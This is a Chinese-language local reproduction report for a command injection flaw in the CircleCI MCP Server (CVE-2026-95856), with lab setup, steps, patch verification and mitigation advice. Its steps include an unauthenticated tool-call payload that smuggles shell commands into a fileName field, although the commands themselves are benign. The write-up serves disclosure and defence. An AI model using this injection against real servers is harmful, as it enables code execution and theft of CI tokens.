> 本库其他报告：[cve-2026-77631-sqlite-mcp/README.md](cve-2026-77631-sqlite-mcp/README.md)（SQLite MCP Server CVE-2026-77631 多语句走私 SQL 注入）

- 2026-12-13 · CVE-2026-150705 (GHSA-3q39-wmcx-q397) · goshs bulkDownload fail-open 未授权越权下载（官方 CVSS 5.9 / VulnCheck 8.7 高危）· 本地复现成功（2.1.9 畸形 ACL + 不可读 ACL 两场景均 200 泄露；main commit 2dc4a11 修复编译对照全部 401）· cve-2026-150705-goshs-bulkdownload/
- 2026-12-12 · CVE-2026-140097 (GHSA-p4f5-76q4-ffq7) · Vite 开发服务器 __vite-browser-external ID 注入 → 任意模块图 import / 文件读取（CVSS v4 Critical 9.1，KEV）· 本地复现成功（6.4.5 读文件成立；RCE 两条 eval 路径均给出不可达原因）· 6.4.6 修复验证通过 · cve-2026-140097-vite-dev-server/

# CVE-2026-95856 本地复现：CircleCI MCP Server 未授权命令注入（run_evaluation_tests → RCE）

## 概要
- **CVE**：CVE-2026-95856（GHSA-m9x7-h9px-p447），CVSS v4.0 9.5 Critical，CWE-78 OS 命令注入
- **组件**：npm 包 `@circleci/mcp-server-circleci`（CircleCI 官方 MCP Server）
- **受影响版本**：< 0.16.1；**修复版本**：0.16.1（PR #169，commit a06e26c0）
- **公告披露**：GHSA 页面标注发布于 2026-07-22；CVE 编号于 2026-12-09 分配收录（CVE.org / OffSeq 均记 12-09）。本文按 CVE 分配日计为新披露。
- **姊妹漏洞**：CVE-2026-95855（DNS rebinding，9.0）、CVE-2026-95858（远端模式无鉴权，9.0）。本文复现的是 95856 的注入本体 + 其在共享令牌远端部署下"无鉴权可达"的组合利用面（对应 95858 部署形态）。

## 漏洞原理
`run_evaluation_tests` 工具根据调用方输入生成 CircleCI pipeline 配置并提交执行。`promptFiles[].fileName` 在 inputSchema 里声明为无约束字符串，被**不加引号**插值进生成的 shell 命令两处：

```bash
echo "<base64>" | base64 -d | gzip -d | sudo tee /prompts/${fileName}
python eval.py ${fileName}
```

攻击者控制 fileName 即可注入任意 shell，该 shell 在 CircleCI runner 的 job 中执行，携带服务器持有的 `$CIRCLE_TOKEN` 与流水线绑定的全部 context/环境密钥。在官方文档的"共享令牌（过渡）"远端部署形态下，0.16.0 的鉴权开关 `REQUIRE_REQUEST_TOKEN` 默认关闭（`isRequestTokenRequired()` 返回 `REQUIRE_REQUEST_TOKEN === 'true'`），网络上的未鉴权调用方即可直达该工具。

## 本地靶场环境
- Fo 自有沙箱，Node v22.20.0（/tmp 安装），纯本地进程，**零第三方流量**
- `@circleci/mcp-server-circleci@0.16.0`，`start=remote` 统一 HTTP+SSD 传输，端口 8011
- `CIRCLECI_TOKEN=dummy-local-token`（服务器侧持有，模拟共享令牌部署）；`CIRCLECI_BASE_URL=http://127.0.0.1:9443` 指向本地 mock CircleCI API（getProject / getPipelineDefinitions / runPipeline 全部本地应答并捕获提交体）
- 本地无 sudo 可执行文件，用等价 stub（`exec "$@"`）替代；cimg runner 镜像本就配置免密 sudo，语义一致

## 复现步骤
1. 启动本地 mock API：`python3 lab/mock_api.py`（监听 127.0.0.1:9443，捕获 runPipeline 提交体）
2. 启动漏洞版 MCP Server：
   ```bash
   CIRCLECI_TOKEN=dummy-local-token CIRCLECI_BASE_URL=http://127.0.0.1:9443 \
   port=8011 start=remote node node_modules/@circleci/mcp-server-circleci/dist/index.js
   ```
3. **不带任何鉴权头**直接 POST `/mcp` 调用工具（见 `lab/mcp_call.py`）：
   ```json
   {"name":"run_evaluation_tests","arguments":{"params":{
     "projectSlug":"gh/fo-lab/demo","branch":"main",
     "promptFiles":[{"fileName":"poc.yml; touch /tmp/foteval_marker; id > /tmp/foteval_whoami #","fileContent":"fo local lab"}]}}}
   ```
   → 返回 200，`Pipeline run successfully`（未鉴权调用被接受）
4. 本地 mock API 捕获的 `runPipeline` 提交体中，`config.content` 生成配置已含未转义注入（`evidence/generated_config.yml`）：
   ```bash
   sudo tee /prompts/poc.yml; touch /tmp/foteval_marker; id > /tmp/foteval_whoami # > /dev/null
   python eval.py poc.yml; touch /tmp/foteval_marker; id > /tmp/foteval_whoami #
   ```
5. 将捕获的生成配置中 file-creation `run:` 块**原样**在本地 bash 执行（`evidence/job_block.sh`，`CIRCLE_NODE_INDEX=0`，等价 runner 环境）：
   - `/tmp/foteval_marker` 被注入段创建 → **注入的 shell 实际执行**
   - `/tmp/foteval_whoami` 写入 `uid=1000(sandbox) ...` → 执行身份取证
   （真实 CircleCI runner 上，这一步即 job 内 RCE，进程持有 `$CIRCLE_TOKEN`）

## 修复版本对照（0.16.1）
- 无鉴权 `tools/call` → **HTTP 401**（fail-closed，`REQUIRE_REQUEST_TOKEN` 默认改为必填）
- 带鉴权 + 元字符 fileName → inputSchema 白名单拒绝：`fileName may only contain letters, numbers, dot, underscore, and hyphen`，无任何执行残留
见 `evidence/patched_0161.txt`。

## 证据清单
- `evidence/mcp_call_0160.txt`：0.16.0 无鉴权调用被接受（200）
- `evidence/runPipeline_body.json` / `evidence/generated_config.yml`：捕获的生成配置（未转义注入两处）
- `evidence/job_block.sh` + `evidence/exec_proof.txt`：生成配置注入段原样执行取证
- `evidence/patched_0161.txt`：0.16.1 双重修复验证

## 修复建议
- 升级至 `@circleci/mcp-server-circleci@0.16.1`
- 无法立即升级时：远端部署设置 `REQUIRE_REQUEST_TOKEN=true`；注意 0.16.1 对依赖无鉴权共享令牌的存量部署是**破坏性变更**（默认拒绝）
- TLS 终结/入口加密不能缓解本问题（缺的是鉴权不是加密）

## 参考
- GHSA-m9x7-h9px-p447：https://github.com/CircleCI-Public/mcp-server-circleci/security/advisories/GHSA-m9x7-h9px-p447
- 修复 PR：https://github.com/CircleCI-Public/mcp-server-circleci/pull/169
- CVE 记录：https://www.cve.org/CVERecord?id=CVE-2026-95856

> 声明：全部实验在本地隔离靶场完成，未接触任何真实 CircleCI 账户、令牌或第三方资产；payload 仅为无害标记（touch/id）。
